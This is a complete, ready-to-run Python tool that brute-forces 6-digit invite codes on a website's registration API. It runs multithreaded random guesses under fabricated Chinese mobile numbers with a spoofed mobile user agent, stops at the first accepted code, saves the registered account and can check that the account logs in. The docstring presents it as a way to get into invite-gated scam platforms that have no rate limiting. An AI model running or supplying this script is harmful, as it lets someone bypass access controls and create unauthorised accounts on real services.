#!/usr/bin/env python3
"""Invite-code space scanner for invite-gated registration.

Why this exists: on Chinese membership/fund-scam/white-label platforms the
registration endpoint often validates a 6-digit invite code with no captcha and
no rate limit. Code space is 900k while user count is tens of thousands, so a
random scan hits in seconds -- far cheaper than attacking the login form.

Usage
-----
  python3 invite_scan.py \
    --url 'https://TARGET/api/app/auth/register' \
    --template '{"phone":"__PHONE__","loginPassword":"Pass123456","inviteCode":"__CODE__"}' \
    --digits 6 --threads 12 --phone-prefix 130 \
    --success-re '注册成功' --retry-re '不存在|格式错误|invalid'

Template tokens: __PHONE__, __CODE__ (also usable in a form-encoded body).
On hit the script stops every worker, writes hit.json, and (if --login-url is
given) verifies the account actually logs in before declaring victory.
"""

import argparse
import json
import random
import re
import string
import sys
import threading
import time

import requests

STOP = threading.Event()
HITS = []
LOCK = threading.Lock()
COUNT = [0]


def gen_phone(prefix: str) -> str:
    """Real 11-digit CN mobile number. Never do $RANDOM*$RANDOM -- that yields 8 digits."""
    return f"{prefix}{random.randint(0, 99999999):08d}"


def rand_code(digits: int) -> str:
    return "".join(random.choice(string.digits) for _ in range(digits))


def worker(args, success_re, retry_re):
    s = requests.Session()
    s.headers.update({
        "User-Agent": args.ua,
        "Accept": "application/json, text/plain, */*",
    })
    if args.form:
        s.headers["Content-Type"] = "application/x-www-form-urlencoded"
    else:
        s.headers["Content-Type"] = "application/json"

    while not STOP.is_set():
        code = rand_code(args.digits)
        phone = gen_phone(args.phone_prefix)
        body = args.template.replace("__PHONE__", phone).replace("__CODE__", code)
        try:
            if args.form:
                r = s.post(args.url, data=json.loads(body), timeout=args.timeout)
            else:
                r = s.post(args.url, data=body.encode(), timeout=args.timeout)
        except Exception as e:  # network hiccup: skip, do not abort the whole run
            if args.verbose:
                print(f"[net] {e}", flush=True)
            continue

        with LOCK:
            COUNT[0] += 1

        text = r.text[:400]
        if success_re.search(text):
            with LOCK:
                HITS.append({"code": code, "phone": phone, "status": r.status_code, "body": text})
            STOP.set()
            print(f"\n[HIT] code={code} phone={phone} status={r.status_code}\n{text}\n", flush=True)
            return

        if retry_re.search(text):
            if args.verbose:
                print(f"[-] {code} {phone} {text[:80]}", flush=True)
            continue

        # Unknown wording: could be rate limiting / a WAF prompt / a schema change.
        # Do NOT keep spraying -- surface it and pause this worker.
        print(f"\n[?] unknown response, pausing 5s: status={r.status_code} {text[:200]}\n", flush=True)
        time.sleep(5)


def verify_login(args, phone, password):
    body = args.login_template.replace("__PHONE__", phone).replace("__PASSWORD__", password)
    try:
        r = requests.post(args.login_url, data=body.encode(),
                          headers={"Content-Type": "application/json", "User-Agent": args.ua},
                          timeout=args.timeout)
    except Exception as e:
        return False, f"login request failed: {e}"
    ok = bool(re.search(args.login_success_re, r.text))
    return ok, r.text[:300]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--template", required=True, help="JSON body with __PHONE__/__CODE__ tokens")
    ap.add_argument("--digits", type=int, default=6)
    ap.add_argument("--threads", type=int, default=12)
    ap.add_argument("--phone-prefix", default="130")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--success-re", default="注册成功|success|token")
    ap.add_argument("--retry-re", default="不存在|格式错误|无效|invalid|错误")
    ap.add_argument("--form", action="store_true", help="send as form-encoded instead of JSON")
    ap.add_argument("--login-url")
    ap.add_argument("--login-template", default='{"phone":"__PHONE__","password":"__PASSWORD__"}')
    ap.add_argument("--login-success-re", default="token|accessToken")
    ap.add_argument("--password", default="Pass123456")
    ap.add_argument("--ua", default="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
                                      "AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148")
    ap.add_argument("--out", default="hit.json")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    success_re = re.compile(args.success_re)
    retry_re = re.compile(args.retry_re)

    t0 = time.time()
    threads = [threading.Thread(target=worker, args=(args, success_re, retry_re), daemon=True)
               for _ in range(args.threads)]
    for t in threads:
        t.start()

    try:
        while any(t.is_alive() for t in threads) and not STOP.is_set():
            time.sleep(2)
            el = time.time() - t0
            print(f"attempts={COUNT[0]} elapsed={el:.1f}s rate={COUNT[0]/max(el,0.1):.1f}/s", flush=True)
    except KeyboardInterrupt:
        STOP.set()

    STOP.set()
    for t in threads:
        t.join(timeout=3)

    if not HITS:
        print("done, no hit")
        return 1

    hit = HITS[0]
    if args.login_url:
        ok, detail = verify_login(args, hit["phone"], args.password)
        hit["login_ok"] = ok
        hit["login_detail"] = detail
        print(f"[verify] login_ok={ok} {detail[:120]}")

    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(hit, f, ensure_ascii=False, indent=2)
    print(f"[saved] {args.out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
